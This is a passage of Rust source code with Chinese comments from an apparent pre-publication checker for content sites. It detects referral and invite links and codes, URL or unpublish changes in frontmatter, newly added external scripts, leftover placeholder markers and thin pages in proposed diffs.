                if let Some(v) = toks.get(i + 1).and_then(|n| scripts.get(*n)).and_then(|v| v.as_str()) {
                    todo.push(v.to_string());
                }
            }
            if matches!(*t, "make" | "gmake" | "$(MAKE)" | "${MAKE}") {
                let mk = makefile.as_ref()?;
                let mut targets: Vec<String> = toks[i + 1..].iter().filter(|x| !x.starts_with('-') && !x.contains('=')).map(|x| x.to_string()).collect();
                if targets.is_empty() {
                    targets.push(mk.first.clone()?);
                }
                for tg in targets {
                    let hits: Vec<&(String, Vec<String>, String)> = mk.targets.iter().filter(|x| x.0 == tg).collect();
                    // 目标不在 Makefile 里（make -C 别的目录、拼出来的目标名）：查不清，scripts/ 下一律拦
                    if hits.is_empty() && !Path::new(&app_dir.join(&tg)).exists() {
                        return None;
                    }
                    for (_, deps, recipe) in hits {
                        todo.push(recipe.clone());
                        todo.extend(deps.iter().map(|d| format!("make {d}")));
                    }
                }
            }
            if ext(t) && !files.contains(&t.to_string()) {
                files.push(t.to_string());
            }
            read_json.extend(script_json(t, [&scripts_dir, app_dir]));
        }
        }
    }
    if i >= files.len() || i >= 200 {
        break;
    }
    // 这些脚本 import / 提到的本地脚本也算；shell 脚本里的命令（make x、python3 x.py）接着展开
    while i < files.len() && i < 200 {
        let f = files[i].clone();
        let base = app_dir.join(&f);
        if let Ok(raw) = std::fs::read_to_string(&base) {
            // JS / Python 里注释提到别的脚本（「由 scripts/capture-exchange-shots.mjs 生成」）不是调用：去掉整行注释再找。
            // shell 脚本里的路径常是拼出来的（"$root/scripts/x.sh"），照原文找
            let shell = f.ends_with(".sh") || f.ends_with(".bash");
            let py = f.ends_with(".py");
            let src: String = if shell { raw } else { raw.lines().filter(|l| { let t = l.trim_start(); !(t.starts_with("//") || t.starts_with("/*") || t.starts_with('*') || (py && t.starts_with('#'))) }).collect::<Vec<_>>().join("\n") };
            for c in &candidates {
                let name = c.rsplit('/').next().unwrap_or(c);
                if src.contains(name) && !files.iter().any(|x| x.rsplit('/').next() == Some(name)) {
                    files.push(c.clone());
                }
            }
            if f.ends_with(".sh") || f.ends_with(".bash") {
                todo.extend(src.lines().filter(|l| l.contains("make ") || l.contains("$(MAKE)")).map(str::to_string));
            }
            for w in src.split(['"', '\'', '`']).skip(1).step_by(2) {
                read_json.extend(script_json(w, [&scripts_dir, base.parent().unwrap_or(app_dir)]));
                if w.starts_with('.') && ext(w) {
                    let p = base.parent().unwrap_or(app_dir).join(w);
                    let rel = p.strip_prefix(app_dir).map(|r| r.to_string_lossy().into_owned()).unwrap_or_else(|_| w.to_string());
                    if !files.contains(&rel) {
                        files.push(rel);
                    }
                }
            }
        }
        i += 1;
    }
    }
    let mut names: Vec<String> = files.iter().map(|f| f.rsplit('/').next().unwrap_or(f).to_string()).collect();
    names.extend(read_json);
    names.sort();
    names.dedup();
    Some(names)
}

/// 表格 / 清单数据文件（截图清单 pages.tsv 这类）：每行都是数据，没有代码
fn table_data(name: &str) -> bool {
    [".tsv", ".csv", ".txt"].iter().any(|e| name.ends_with(e))
}

/// scripts/ 里构建、检查都不会跑到的脚本，和它们都没读到的数据文件（比如截图来源清单 .json / .tsv）
fn idle_script(file: &str, build: &[String]) -> bool {
    let name = file.rsplit('/').next().unwrap_or(file);
    let helper = ["mjs", "js", "cjs", "ts", "mts", "py"].iter().any(|e| name.ends_with(&format!(".{e}"))) || ((name.ends_with(".json") || table_data(name)) && !hard_forbidden(name));
    file.split('/').any(|s| s == "scripts") && helper && !build.iter().any(|b| b == name)
}

/// Python 一行里的元组括号换成方括号：前面紧挨着的是 `[` `,` `(` `:` 或行首的 `(` 是元组；
/// 前面是名字或 `)` `]` 的是调用，原样留着（data_line 照样当代码拦）
fn py_tuples(line: &str) -> String {
    let mut out = String::new();
    let (mut quote, mut prev, mut stack): (Option<char>, Option<char>, Vec<bool>) = (None, None, Vec::new());
    let mut chars = line.chars();
    while let Some(c) = chars.next() {
        if let Some(q) = quote {
            out.push(c);
            if c == '\\' {
                if let Some(e) = chars.next() {
                    out.push(e);
                }
            } else if c == q {
                quote = None;
                prev = Some(c);
            }
            continue;
        }
        match c {
            '"' | '\'' => {
                quote = Some(c);
                out.push(c);
            }
            '(' => {
                let tuple = prev.is_none_or(|p| matches!(p, '[' | ',' | '(' | ':'));
                stack.push(tuple);
                out.push(if tuple { '[' } else { '(' });
            }
            ')' => out.push(if stack.pop().unwrap_or(false) { ']' } else { ')' }),
            _ => out.push(c),
        }
        if !c.is_whitespace() {
            prev = Some(c);
        }
    }
    out
}

fn generated_by_build(file: &str, generated: &[String]) -> bool {
    let name = file.rsplit('/').next().unwrap_or(file);
    !hard_forbidden(file) && generated.iter().any(|g| g == name)
}

/// 构建脚本生成的清单（`serif-fonts.json` 这类，见 build_outputs）里点名的资源文件：新加的、新清单里写着它；删掉的、旧清单里写着它。
/// 它们和清单是同一次生成的结果：czneo 标题用了新字，字体子集重新生成一份带内容哈希的 woff2、删掉旧的，清单跟着换文件名。
/// 只认字体和图片，代码文件不算。`added` / `removed` 是清单这次加上 / 删掉的行。
pub fn manifest_asset(file: &str, new_file: bool, deleted: bool, added: &str, removed: &str) -> bool {
    let name = file.rsplit('/').next().unwrap_or(file);
    let asset = ["woff2", "woff", "ttf", "otf", "eot", "png", "jpg", "jpeg", "webp", "avif", "gif", "ico"].iter().any(|e| name.ends_with(&format!(".{e}")));
    asset && name.len() > 5 && !hard_forbidden(file) && ((new_file && added.contains(name)) || (deleted && removed.contains(name)))
}

/// frontmatter 里改了网址（slug / permalink / url / aliases / redirect_from 的旧行被删）或把页面改成不可见
/// （draft → true、published → false、noindex → true）：返回那个键
fn url_or_unpublish_change(removed: &[String], added: &[String]) -> Option<&'static str> {
    // 只认 frontmatter 顶层的键：没有缩进、不是列表项（正文里 sources 列表的 `  - url:` 不算）
    fn kv(l: &str) -> Option<(String, String)> {
        if l.starts_with([' ', '\t']) {
            return None;
        }
        let t = l.trim();
        if t.starts_with('-') || t.starts_with('#') {
            return None;
        }
        let (k, v) = t.split_once(':')?;
        let k = k.trim().trim_matches(['"', '\'']).to_ascii_lowercase();
        if k.is_empty() || !k.chars().all(|c| c.is_ascii_alphanumeric() || c == '_') {
            return None;
        }
        Some((k, v.trim().trim_end_matches(',').trim_matches(['"', '\'']).to_ascii_lowercase()))
    }
    let before = |key: &str| removed.iter().filter_map(|l| kv(l)).find(|(k, _)| k == key).map(|(_, v)| v);
    let after = |key: &str| added.iter().filter_map(|l| kv(l)).find(|(k, _)| k == key).map(|(_, v)| v);
    for l in removed {
        let Some((k, _)) = kv(l) else { continue };
        match k.as_str() {
            "slug" => return Some("slug"),
            "permalink" => return Some("permalink"),
            "url" => return Some("url"),
            "aliases" => return Some("aliases"),
            "redirect_from" => return Some("redirect_from"),
            _ => {}
        }
    }
    // 改成不可见：原来不是（或原来没写这个键）、现在是
    if after("draft").as_deref() == Some("true") && before("draft").as_deref() != Some("true") {
        return Some("draft");
    }
    if after("published").as_deref() == Some("false") && before("published").as_deref() != Some("false") {
        return Some("published");
    }
    if after("noindex").as_deref() == Some("true") && before("noindex").as_deref() != Some("true") {
        return Some("noindex");
    }
    None
}

/// 这次改动里新建的页面文件（给「允许的动作」核对：方案没允许写新页面却新建了页面就拦）
pub fn new_page_files(diff: &str) -> Vec<String> {
    split_diff(diff).into_iter().filter(|f| f.new_file && is_page_file(&f.file)).map(|f| f.file).collect()
}

/// 这个站的页面是不是就放在根目录 docs/ 下：用文档工具建站（VitePress、Docusaurus 这类），或者直接发布 docs 目录。
pub fn docs_are_published(app_dir: &Path, out_dir: &str) -> bool {
    const TOOLS: &[&str] = &["vitepress", "vuepress", "docusaurus", "@docusaurus/core", "nextra", "rspress", "docsify", "docsify-cli", "fumadocs-core"];
    out_dir.trim_start_matches("./").split('/').next() == Some("docs") || app_dir.join("mkdocs.yml").is_file() || declared_deps(app_dir).iter().any(|d| TOOLS.contains(&d.as_str()))
}

/// 去掉 diff 里根目录 docs/ 下的 Markdown：别的站点放的是项目自己的说明、计划、核对记录，不会上线，
/// 上线判定、内容质检、线上验收的文字都不该算它们。从 docs/ 外面挪进来的不去掉（原来的页面没了，要照常判断）。
pub fn without_internal_docs(diff: &str) -> String {
    let mut out = String::with_capacity(diff.len());
    let mut keep = true;
    for line in diff.split_inclusive('\n') {
        if let Some(rest) = line.strip_prefix("diff --git ") {
            let file = rest.trim_end().split(" b/").nth(1).unwrap_or(rest);
            keep = !(rest.starts_with("a/docs/") && file.starts_with("docs/") && [".md", ".mdx", ".markdown"].iter().any(|e| file.ends_with(e)));
        }
        if keep {
            out.push_str(line);
        }
    }
    out
}

/// 推荐相关的英文词（链接、字段名里出现）
const MONEY_WORDS: &[&str] = &["referral", "invite", "affiliate", "promo", "coupon", "rebate", "refcode", "ref_code", "kickback"];

/// 交易所官网上的说明页：帮助中心、常见问题、公告、博客、学院、条款。讲返佣规则的文章必然引用
/// 「推荐计划规则」这类页面，网址里天然带 referral / affiliate，但它们是给读者核对规则的来源，不是推荐链接。
const INFO_PATHS: &[&str] = &["/help", "/support", "/faq", "/learn", "/blog", "/academy", "/announcement", "/news", "/terms", "/legal", "/docs", "/rules", "/zendesk", "/hc/"];

/// 网址里含推荐词、但本身是普通英文词的段：promotion 含 promo，可它是「活动 / 推广」页（Bitget 把防钓鱼的「官方验证通道」
/// 也放在 /promotion/official-verification 下），不带推荐人标识，挣不到钱。带 ?ref= / 推荐词参数的照样算
const PLAIN_WORDS: &[&str] = &["promotion", "promotions", "promotional"];

/// 网址里有没有推荐词：按字母数字切段，去掉 PLAIN_WORDS 里的整段再找
fn url_has_money_word(url: &str) -> bool {
    let kept: Vec<&str> = url.split(|c: char| !c.is_ascii_alphanumeric() && c != '_').filter(|t| !PLAIN_WORDS.contains(t)).collect();
    let rest = kept.join("/");
    MONEY_WORDS.iter().any(|w| rest.contains(w))
}

/// 外部链接是不是说明页（见 INFO_PATHS）：只看路径，不看域名和查询参数
fn info_page_url(url: &str) -> bool {
    let path = url.split_once("://").map(|(_, r)| r).unwrap_or(url);
    let path = path.find('/').map(|i| &path[i..]).unwrap_or("/");
    let path = path.split(['?', '#']).next().unwrap_or("/").to_lowercase();
    INFO_PATHS.iter().any(|p| path.contains(p))
}

/// 一行里真正带钱的部分：推荐 / 跳转链接（?ref=、/go/、带推荐词的外部链接）、data-ref 属性、写着的码（邀请码：GATE8888）、
/// 带推荐词的字段 / 变量 / 组件名（refCode、bn.inviteeKickback、ReferralBox）。空＝这行和钱无关。
/// 改动前后比较的就是这些：同样的链接和码只是挪了位置、换了旁边的说法，不算改动推荐内容；
/// 正文里讲「怎么填邀请码」「返佣是什么」、站内文章链接（/guides/invite-code-rebate/）都不算。
pub fn money_atoms(line: &str) -> Vec<String> {
    let mut out: Vec<String> = Vec::new();
    let seps = |c: char| c.is_whitespace() || matches!(c, '"' | '\'' | '(' | ')' | '[' | ']' | '<' | '>' | '`' | ',' | '，' | '。' | '）' | '（' | '{' | '}');
    for t in line.split(seps).filter(|t| !t.is_empty()) {
        let l = t.to_lowercase();
        // 带推荐词的外部链接算推荐链接，但帮助中心、常见问题这类说明页不算（带 ?ref= 的照样算，不管路径）
        if l.contains("?ref=") || l.contains("&ref=") || l.contains("/go/") || (l.starts_with("http") && url_has_money_word(&l) && !info_page_url(&l)) {
            out.push(drop_tracking(t.trim_end_matches(['.', ';', ':', '!'])));
        }
    }
    // 网址里没有推荐词、码写在路径里的邀请链接（https://www.okx.com/join/OK6669）
    for u in join_links(line) {
        if !out.contains(&u) {
            out.push(u);
        }
    }
    // data-ref-code="binance" 这类属性：属性名加值
    for (i, _) in line.match_indices("data-ref") {
        let rest = &line[i..];
        let end = rest.find(|c: char| c.is_whitespace() || c == '>').unwrap_or(rest.len());
        out.push(rest[..end].to_string());
    }
    // 写着的码
    for k in ["邀请码", "推荐码", "优惠码", "返佣码"] {
        for (i, _) in line.match_indices(k) {
            let rest = line[i + k.len()..].trim_start_matches(|c: char| c.is_whitespace() || matches!(c, '：' | ':' | '「' | '“' | '"' | '`' | '*'));
            let code: String = rest.chars().take_while(|c| c.is_ascii_alphanumeric()).collect();
            if code.chars().count() >= 4 {
                out.push(format!("{k}{code}"));
            }
        }
    }
    // 字段 / 变量 / 组件名：驼峰、带下划线或点的标识符里有推荐词（英文正文里的 invite、Referral 不算）
    for t in line.split(|c: char| !(c.is_ascii_alphanumeric() || c == '_' || c == '.' || c == '$')).filter(|t| !t.is_empty()) {
        let t = t.trim_matches('.');
        let l = t.to_lowercase();
        let ident = t.chars().skip(1).any(|c| c.is_ascii_uppercase()) || t.contains('_') || t.contains('.');
        if ident && !l.contains("http") && MONEY_WORDS.iter().any(|w| l.contains(w)) && !out.iter().any(|o| o.contains(t)) {
            // 字段带着值一起算（inviteCode: "ABC" → inviteCode=abc）：只换值不换字段名也能看出来
            let value = line.find(t).map(|i| &line[i + t.len()..]).and_then(|rest| {
                let r = rest.trim_start().trim_start_matches([':', '=']).trim_start();
                let v: String = r.trim_start_matches(['"', '\'', '`']).chars().take_while(|c| c.is_ascii_alphanumeric() || *c == '_' || *c == '-').collect();
                (!v.is_empty() && rest.trim_start().starts_with([':', '='])).then_some(v)
            });
            out.push(match value { Some(v) => format!("{t}={v}"), None => t.to_string() });
        }
    }
    out.dedup();
    out
}

/// 站内 /go/ 跳转链接只按「路径 + 带推荐码的参数」比：跳到哪家、用哪个推荐码由 /go/okx 和站点配置决定，
/// 标来源页的 ?src=、选语言的 ?l=fr、utm_* 这些参数换了不是新的推荐链接。ref、code、invite 这类参数照留
fn drop_tracking(atom: &str) -> String {
    let Some((path, query)) = atom.split_once('?').filter(|(p, _)| p.to_ascii_lowercase().contains("/go/")) else { return atom.to_string() };
    let keep: Vec<&str> = query.split('&').filter(|kv| {
        let k = kv.split('=').next().unwrap_or("").to_ascii_lowercase();
        ["ref", "code", "invite", "aff", "promo", "coupon", "rebate", "kick"].iter().any(|w| k.contains(w))
    }).collect();
    if keep.is_empty() { path.to_string() } else { format!("{path}?{}", keep.join("&")) }
}

/// 推荐 / 邀请 / 返佣相关的内容：改动里删改了带这些标记的行（见 `money_atoms`），按拦截等级判断要不要拦。
pub fn touches_money(line: &str) -> bool {
    !money_atoms(line).is_empty()
}

/// 新加的推荐原子里只有名字、不带值的字段 / 变量（`d.Referral`、`exchangeReferral`），连同名字的最后一段（`Referral`）。
/// 这类名字要是改动前的站点里从来没有，就是这次新起的：后面挂不上站点已有的推荐码 / 链接，
/// 新写的码和链接在自己那一行会单独算（见 `money_atoms`）。coingree 给「邀请码怎么填」一节起名 exchangeReferral 就是这样
/// `d.Referral = exchangeReferral(...)` 记成 `d.Referral=exchangeReferral`：值也是带推荐词的名字（不是码），两个名字都要是新起的，
/// 返回的是要查的全部名字。值是码（`refCode=ABC123`）的不算。
pub fn bare_money_names(diff: &str) -> Vec<(String, Vec<String>)> {
    let last = |n: &str| n.trim_start_matches('$').rsplit('.').next().unwrap_or("").to_string();
    added_money_atoms(diff)
        .into_iter()
        .filter(|a| !a.contains(['/', ':', '?']) && a.is_ascii())
        .filter_map(|a| {
            let names: Vec<String> = match a.split_once('=') {
                None => vec![last(&a)],
                Some((n, v)) if MONEY_WORDS.iter().any(|w| v.to_lowercase().contains(w)) && v.chars().any(|c| c.is_ascii_lowercase()) => vec![last(n), v.to_string()],
                Some(_) => return None,
            };
            names.iter().all(|n| n.len() > 2).then_some((a, names))
        })
        .collect()
}

/// 改动前的代码（`git grep -i` 出来的行）里有没有以 `last` 结尾的推荐字段 / 变量名。英文正文里的 Referral 不算（见 `money_atoms`）
pub fn money_name_in(lines: &str, last: &str) -> bool {
    lines.lines().any(|l| {
        money_atoms(l).iter().any(|a| {
            let (name, value) = a.split_once('=').unwrap_or((a, ""));
            name.trim_start_matches('$').rsplit('.').next() == Some(last) || value == last
        })
    })
}

/// 一个链接是不是推荐链接（见 `money_atoms`），是就返回比较用的写法
pub fn money_links(href: &str) -> Vec<String> {
    money_atoms(href).into_iter().filter(|a| a.contains('/')).collect()
}

/// 一行里的邀请链接（见 `join_link`）；JSON 里转义的引号、Markdown 的 * 也当分隔
fn join_links(line: &str) -> Vec<String> {
    let seps = |c: char| c.is_whitespace() || matches!(c, '"' | '\'' | '(' | ')' | '[' | ']' | '<' | '>' | '`' | ',' | '，' | '。' | '）' | '（' | '{' | '}' | '\\' | '*');
    line.split(seps).map(|t| t.trim_end_matches(['.', ';', ':', '!'])).filter(|t| join_link(t)).map(str::to_string).collect()
}

/// 网址里没有推荐词、码直接写在路径或参数里的邀请链接：`https://www.okx.com/join/OK6669`、`/signup/ABC123`、`?vipCode=abcd`
fn join_link(u: &str) -> bool {
    let Some((_, rest)) = u.split_once("://").filter(|(s, _)| s.eq_ignore_ascii_case("http") || s.eq_ignore_ascii_case("https")) else { return false };
    let (path, query) = rest.split(['#']).next().unwrap_or("").split_once('?').unwrap_or((rest.split('#').next().unwrap_or(""), ""));
    let word = |s: &str| s.len() >= 3 && s.bytes().all(|b| b.is_ascii_alphanumeric() || matches!(b, b'_' | b'-'));
    let coded = |s: &str| word(s) && s.bytes().any(|b| b.is_ascii_uppercase() || b.is_ascii_digit());
    let segs: Vec<&str> = path.split('/').skip(1).collect();
    let in_path = segs.windows(2).any(|w| match w[0].to_ascii_lowercase().as_str() {
        "join" => word(w[1]),
        "a" | "r" | "i" | "register" | "signup" | "sign-up" | "partner" => coded(w[1]),
        _ => false,
    });
    in_path || query.split('&').filter_map(|q| q.split_once('=')).any(|(k, v)| {
        let k = k.to_ascii_lowercase();
        (k.ends_with("code") || matches!(k.as_str(), "channelid" | "clickid")) && word(v)
    })
}

/// 文字里写着的邀请码（「邀请码ABCD12」）
pub fn written_codes(text: &str) -> Vec<String> {
    text.lines().flat_map(money_atoms).filter(|a| ["邀请码", "推荐码", "优惠码", "返佣码"].iter().any(|k| a.starts_with(k))).collect()
}

/// 一行里真正有值的推荐内容：推荐链接、写着的码、推荐字段后面引号里的码或网址。只有名字的变量、模板拼出来的 `/go/` 不算
fn money_literals(line: &str) -> Vec<String> {
    let mut v: Vec<String> = money_links(line).into_iter().filter(|a| !a.ends_with("/go/")).collect();
    // 写着的码按码本身找：原文多半是「邀请码 ABCD12」，中间有空格（见 money_grep）
    v.extend(written_codes(line).iter().map(|a| a.trim_start_matches(['邀', '请', '推', '荐', '优', '惠', '返', '佣', '码']).to_string()));
    let low = line.to_ascii_lowercase();
    for w in MONEY_WORDS {
        for (i, _) in low.match_indices(w) {
            // 字段名剩下的部分、引号、空格、冒号或等号，后面是引号里的值
            let rest = line[i + w.len()..].trim_start_matches(|c: char| c.is_ascii_alphanumeric() || c == '_').trim_start_matches(['"', '\'']).trim_start();
            let Some(rest) = rest.strip_prefix([':', '=']).map(|r| r.trim_start_matches(['=', ' ', '\t'])) else { continue };
            let Some(q) = rest.chars().next().filter(|c| matches!(c, '"' | '\'' | '`')) else { continue };
            let Some(val) = rest[1..].split(q).next() else { continue };
            let code = val.len() >= 4 && !val.contains(|c: char| c.is_whitespace() || matches!(c, '{' | '$' | '%')) && val.is_ascii() && (val.starts_with("http") || val.bytes().any(|b| b.is_ascii_digit()) || val.bytes().all(|b| b.is_ascii_uppercase()));
            if code {
                v.push(val.to_string());
            }
        }
    }
    v
}

/// 差异里加上 / 去掉的推荐值（文件，值），两边都有的抵掉；测试代码不看
pub fn money_values(diff: &str) -> (Vec<(String, String)>, Vec<(String, String)>) {
    let files: Vec<FileDiff> = split_diff(diff).into_iter().filter(|f| !test_source(&f.file) || is_page_file(&f.file)).collect();
    let pick = |lines: fn(&FileDiff) -> &Vec<String>| {
        let mut v: Vec<(String, String)> = files.iter().flat_map(|f| lines(f).iter().flat_map(|l| money_literals(l)).map(|a| (f.file.clone(), a)).collect::<Vec<_>>()).collect();
        v.sort();
        v.dedup();
        v
    };
    let (added, removed) = (pick(|f| &f.added), pick(|f| &f.removed));
    let not_in = |v: &[(String, String)], o: &[(String, String)]| v.iter().filter(|(_, a)| !o.iter().any(|(_, b)| a == b)).cloned().collect::<Vec<_>>();
    (not_in(&added, &removed), not_in(&removed, &added))
}

/// 新加的外部脚本 / 嵌入页面（文件，地址）；同一份差异里删掉过同一个地址的不算。没有网页可比的站点用
pub fn added_externals(diff: &str) -> Vec<(String, String)> {
    let urls = |l: &str| {
        let low = l.to_ascii_lowercase();
        ["script", "iframe", "embed", "object"]
            .iter()
            .flat_map(|t| crate::site_make::tags(l, &low, t))
            .filter_map(|t| crate::site_make::attr(t, " src").or_else(|| crate::site_make::attr(t, " data")))
            .filter(|u| u.starts_with("http") || u.starts_with("//"))
            .collect::<Vec<_>>()
    };
    let files: Vec<FileDiff> = split_diff(diff).into_iter().filter(|f| !test_source(&f.file) || is_page_file(&f.file)).collect();
    let gone: Vec<String> = files.iter().flat_map(|f| f.removed.iter().flat_map(|l| urls(l))).collect();
    let mut v: Vec<(String, String)> = files.iter().flat_map(|f| f.added.iter().flat_map(|l| urls(l)).map(|u| (f.file.clone(), u)).collect::<Vec<_>>()).filter(|(_, u)| !gone.contains(u)).collect();
    v.sort();
    v.dedup();
    v
}

/// `_redirects` 里的来源管不管得到这个旧页面（`/a`、`/:lang/a`、`/旧目录/*`）
pub fn redirect_covers(from: &str, page: &str) -> bool {
    match from.strip_suffix("/*") {
        Some(dir) => page == dir || page.starts_with(&format!("{}/", dir.trim_end_matches('/'))),
        None => redirect_hits(from, page) || from.strip_suffix(".html").is_some_and(|f| redirect_hits(f, page)),
    }
}

/// 指向本站自己的完整网址换成站内相对链接（https://iepto.com/en/guides/x → /en/guides/x），推荐判定前用：
/// 站内文章链接本来就不算推荐链接（见 `money_atoms`），但 AI 有时写成带域名的完整网址，原来就被当成
/// 「带推荐词的外部链接」拦下（iepto 的 OKX 注册教程链到自己的 /en/guides/exchange-referral-code-rules）。
/// 本站的 /go/ 跳转、带 ?ref= 的照样算推荐链接；只认整个主机名（iepto.com.evil.com 不换）
pub fn self_links_relative(diff: &str, domain: &str) -> String {
    let d = domain.trim().trim_end_matches('/').to_ascii_lowercase();
    let d = d.trim_start_matches("https://").trim_start_matches("http://").trim_start_matches("www.");
    if d.is_empty() || !d.contains('.') {
        return diff.to_string();
    }
    let mut out = diff.to_string();
    for scheme in ["https://", "http://"] {
        for host in [format!("www.{d}"), d.to_string()] {
            let from = format!("{scheme}{host}/");
            // 大小写不敏感地找主机名
            let mut res = String::with_capacity(out.len());
            let lower = out.to_ascii_lowercase();
            let mut i = 0;
            while let Some(j) = lower[i..].find(&from) {
                res.push_str(&out[i..i + j]);
                res.push('/');
                i += j + from.len();
            }
            res.push_str(&out[i..]);
            out = res;
        }
    }
    out
}

/// 改动里新加的推荐内容（链接、码、字段）：上线前查一下改动前的站点里有没有，已有的（比如换个位置再引用 refCode）不算新增。
/// 改动里删掉的推荐链接 / 码 / 字段（文件，推荐内容）：调用方查改动后的同一个文件里还有没有，填 `Rules::kept`
pub fn removed_money_atoms(diff: &str) -> Vec<(String, String)> {
    let mut v: Vec<(String, String)> = split_diff(diff).iter().filter(|f| !f.deleted).flat_map(|f| f.removed.iter().flat_map(|r| money_atoms(r)).map(|a| (f.file.clone(), a)).collect::<Vec<_>>()).collect();
    v.sort();
    v.dedup();
    v
}

/// 在仓库里找一个推荐原子用的 `git grep` 参数（不含版本和路径）。
/// 写着的码（「邀请码BNB6669」）是去掉空格、冒号、引号拼出来的，原文多半是「邀请码 BNB6669」：按整词找码本身。
/// bgvar 站里有一百多处「邀请码 BNB6669」，拿拼出来的写法去搜一处都找不到，扩写注册页就被当成换了邀请码
pub fn money_grep(atom: &str) -> Vec<&str> {
    match ["邀请码", "推荐码", "优惠码", "返佣码"].iter().find_map(|k| atom.strip_prefix(k)).filter(|c| !c.is_empty() && c.chars().all(|x| x.is_ascii_alphanumeric())) {
        Some(code) => vec!["grep", "-q", "-w", "-F", "-e", code],
        None => vec!["grep", "-q", "-F", "-e", atom],
    }
}

pub fn added_money_atoms(diff: &str) -> Vec<String> {
    let mut v: Vec<String> = split_diff(diff).iter().flat_map(|f| f.added.iter().flat_map(|a| money_atoms(a))).collect();
    v.sort();
    v.dedup();
    v
}

/// 全托管的判定：返回不能自动上线的原因（空＝可以）。
/// 公开内容里不该出现的内部痕迹（开发注释、占位、内部说明）。只认很明确的标记，避免误伤正文。
const LEAK_MARKERS: &[&str] = &["TODO", "FIXME", "TBD", "lorem ipsum", "placeholder", "待补图", "待补充", "占位图", "占位文字", "上线前替换", "此处插入", "本文由 AI 生成", "按提示词", "via.placeholder.com", "dummyimage.com", "placehold.co"];

/// 文字里有没有内部痕迹（开发注释、占位、内部说明），有就返回是哪个标记。
/// 英文标记要整词：TODO / FIXME / TBD 这种代码里的写法还要大小写一致（西班牙语的 todo / todos 是「全部」，不能算）；
/// lorem ipsum、placeholder 不分大小写但也要整词；中文标记和占位图域名照旧按包含算。
/// 「待补充」是正常说法里也会出现的词（「认证待补充」＝认证还没补）：前面紧挨着汉字、后面又没接着汉字的不算，
/// 「（待补充）」「待补充：」「这里待补充数据」照样算。
pub fn leak_marker(text: &str) -> Option<&'static str> {
    leak_marker_except(text, &[])
}

const LEAK_NOTE: &str = "正文里像是混进了内部说明或占位（「";

/// 判定说明里提到的是哪几个标记
pub fn leak_marks_in(note: &str) -> Vec<String> {
    note.split(LEAK_NOTE).skip(1).filter_map(|x| x.split('」').next()).map(str::to_string).collect()
}

/// 同上，`skip` 里的标记已经看过、没问题，不再报（别的照报）
pub fn leak_marker_except(text: &str, skip: &[String]) -> Option<&'static str> {
    let lower = text.to_lowercase();
    let han = |c: char| ('\u{4e00}'..='\u{9fff}').contains(&c);
    LEAK_MARKERS.iter().copied().filter(|m| !skip.iter().any(|s| s == m)).find(|m| {
        if *m == "待补充" {
            return text.match_indices(m).any(|(i, _)| !text[..i].chars().next_back().is_some_and(han) || text[i + m.len()..].chars().next().is_some_and(han));
        }
        if !m.is_ascii() || m.contains('.') {
            return lower.contains(&m.to_lowercase());
        }
        let code = m.chars().all(|c| c.is_ascii_uppercase());
        let (hay, needle) = if code { (text, m.to_string()) } else { (lower.as_str(), m.to_lowercase()) };
        hay.match_indices(needle.as_str()).any(|(i, _)| {
            let word = |c: char| c.is_ascii_alphanumeric() || c == '_';
            let (before, after) = (&hay[..i], &hay[i + needle.len()..]);
            // HTML 属性 / 组件参数 / 对象键（placeholder="USDT, BTC…"、placeholder={…}、placeholder: …）和 CSS 的 ::placeholder 是代码写法，不是正文
            // （excxf 的交易所页模板整页一行，加一段 FAQ 就整行算新加的，搜索框原有的 placeholder 属性被当成了占位）
            let syntax = !code && (matches!(after.trim_start().chars().next(), Some('=' | ':')) || before.ends_with(':'));
            !before.chars().next_back().is_some_and(word) && !after.chars().next().is_some_and(word) && !syntax && !(*m == "placeholder" && placeholder_in_prose(before, after))
        })
    })
}

/// 英文教程里正常用到的 placeholder（"Missing or placeholder site details are a common reason applications are rejected."）：
/// 在一句完整的话中间，后面跟的不是「text / image」这类占位物，整句也没说要替换、上线前再补。
/// 单独出现、在括号里、句子太短或没有句末标点的都不算正常用法，照样报。
fn placeholder_in_prose(before: &str, after: &str) -> bool {
    const THINGS: &[&str] = &["text", "texts", "copy", "content", "image", "images", "img", "photo", "photos", "picture", "pictures", "logo", "logos", "icon", "icons", "headline", "title", "description", "paragraph", "section", "page", "value", "values", "data", "link", "links", "url", "number", "numbers", "for", "here", "goes"];
    const LEFTOVER: &[&str] = &["replace", "replaced", "replacing", "launch", "insert", "update", "updated", "later", "until", "soon", "lorem", "ipsum", "draft", "todo", "tbd", "this", "here", "will"];
    let edge = |c: char| matches!(c, '!' | '?' | '。' | '！' | '？' | '\n' | '<' | '>' | '"' | '`' | '|' | '(' | ')' | '[' | ']' | '{' | '}' | '（' | '）' | '“' | '”' | '「' | '」' | ':' | '：' | ';' | '；');
    // 句号要后面是空白或结尾才算断句（example.com、3.5 不算）
    let stop = |s: &str, i: usize, c: char| edge(c) || (c == '.' && !s[i + 1..].chars().next().is_some_and(|n| n.is_ascii_alphanumeric()));
    let from = before.char_indices().rev().find(|(i, c)| stop(before, *i, *c)).map_or(0, |(i, c)| i + c.len_utf8());
    let Some((to, end)) = after.char_indices().find(|(i, c)| stop(after, *i, *c)) else { return false };
    if !matches!(end, '.' | '!' | '?') {
        return false;
    }
    let words = |s: &str| s.split(|c: char| !c.is_ascii_alphanumeric()).filter(|w| !w.is_empty()).map(str::to_lowercase).collect::<Vec<_>>();
    let (left, right) = (words(&before[from..]), words(&after[..to]));
    let hit = |list: &[&str], w: &String| list.contains(&w.as_str());
    !left.is_empty() && left.len() + right.len() >= 8 && right.first().is_some_and(|w| !hit(THINGS, w)) && !left.iter().chain(&right).any(|w| hit(LEFTOVER, w))
}

/// 文字量：汉字按字、其它按词（粗算，只用于判断「新页面是不是太薄」）。
pub fn text_units(s: &str) -> usize {
    let (cjk, words) = text_parts(s);
    cjk + words
}

/// 文字量拆开算：（汉字 / 假名 / 谚文的字数，其它语言的词数）
pub fn text_parts(s: &str) -> (usize, usize) {
    let cjk = s.chars().filter(|c| ('\u{4e00}'..='\u{9fff}').contains(c) || ('\u{3040}'..='\u{30ff}').contains(c) || ('\u{ac00}'..='\u{d7af}').contains(c)).count();
    let words = s.split(|c: char| !c.is_ascii_alphanumeric()).filter(|w| w.len() >= 2).count();
    (cjk, words)
}

/// 正文下限按「字」定（中文）。英文等不用汉字的页面按词算，一个英文词大约顶 1.6–1.7 个汉字，
/// 下限折成 3/5（1500 字 ≈ 900 词）。原来直接拿 1500 去比英文词数：stocknas 杠杆 ETF 指南的英文版 1483 词被判「偏薄」，
/// 同一篇的中文版却过了；多语种站的英文版几乎每篇都会卡在这里。
pub fn word_floor(min_zi: usize) -> usize {
    min_zi * 3 / 5
}


